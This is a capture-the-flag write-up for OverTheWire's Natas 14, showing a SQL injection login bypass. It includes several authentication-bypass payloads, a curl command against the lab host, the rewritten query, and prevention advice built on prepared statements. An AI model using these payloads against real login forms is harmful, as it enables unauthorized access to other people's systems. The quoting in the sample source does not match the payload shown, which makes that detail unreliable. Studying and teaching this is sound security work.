# Natas 14

## Objective

Bypass the login form on Natas 14 without valid credentials and retrieve the password for `natas15`.

---

## Vulnerability Category

**SQL Injection** — authentication query manipulation

---

## Recon Process

**Browser observations**

- Standard username/password login form (POST).
- Failed login returns generic error.

**Source code analysis**

```php
$query = "SELECT * FROM users WHERE username='" . $_POST['username'] . "' AND password='" . $_POST['password'] . "'";
$result = mysql_query($query);
if ($result->num_rows === 1) {
    // success — show password
}
```

User input is concatenated directly into SQL — classic injection point.

**Hypothesis**

Inject into the username field to make the WHERE clause always true, commenting out the password check.

---

## Vulnerability Analysis

**SQL Injection** occurs when untrusted input alters SQL syntax. Here, a crafted username can close the string, inject `OR 1=1`, and comment out the remainder.

**Developer mistake:** Dynamic SQL built with string concatenation instead of prepared statements.

**OWASP mapping:** **A03:2021 – Injection**

---

## Step-by-Step Solution

### Browser / Burp

POST with malicious username:

| Field | Value |
|-------|-------|
| `username` | `" OR 1=1 #` |
| `password` | *(anything)* |

Alternative payloads:

```
' OR '1'='1' --
" OR ""="
admin' --
```

### cURL

```bash
curl -s -u natas14:YOUR_PASS \
  -d 'username=" OR 1=1 #' \
  -d 'password=x' \
  http://natas14.natas.labs.overthewire.org/
```

### Resulting query (conceptual)

```sql
SELECT * FROM users WHERE username="" OR 1=1 #'" AND password='x'
```

`#` comments out the password clause in MySQL.

---

## Explanation

SQL parsers treat `'`, `"`, and comment sequences (`#`, `--`) as syntax. Injecting `OR 1=1` makes the condition true for all rows. If exactly one row returns (or any row satisfies login logic), authentication succeeds without knowing the password.

```mermaid
flowchart LR
    A[User input in query string] --> B[SQL parser]
    B --> C[Modified logic: OR 1=1]
    C --> D[Unauthorized login success]
```

---

## Prevention

```php
$stmt = $pdo->prepare('SELECT * FROM users WHERE username = ? AND password = ?');
$stmt->execute([$username, $password_hash_verify_input]);
```

- **Prepared statements** with bound parameters (PDO, mysqli).
- Store **password hashes** (bcrypt/Argon2), never plaintext.
- Use least-privilege DB accounts.
- WAF is defense-in-depth only — fix the code.

**OWASP:** Parameterize all queries; never concatenate user input.

---

## Skills Practiced

- ✔ SQL Injection
- ✔ Authentication bypass
- ✔ Burp Suite
- ✔ MySQL comment syntax

---

## Real World Scenario

Login SQLi remains common in legacy PHP apps. Automated tools (sqlmap) and manual payloads extract entire databases from vulnerable auth endpoints — often yielding admin password hashes in minutes.

**Example:** `' OR 1=1--` on a corporate VPN portal returned 200 OK with an employee session cookie — rated Critical.

---

## References

- [OWASP — SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [PortSwigger — SQL injection](https://portswigger.net/web-security/sql-injection)
- [OWASP — Query Parameterization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Query_Parameterization_Cheat_Sheet.html)
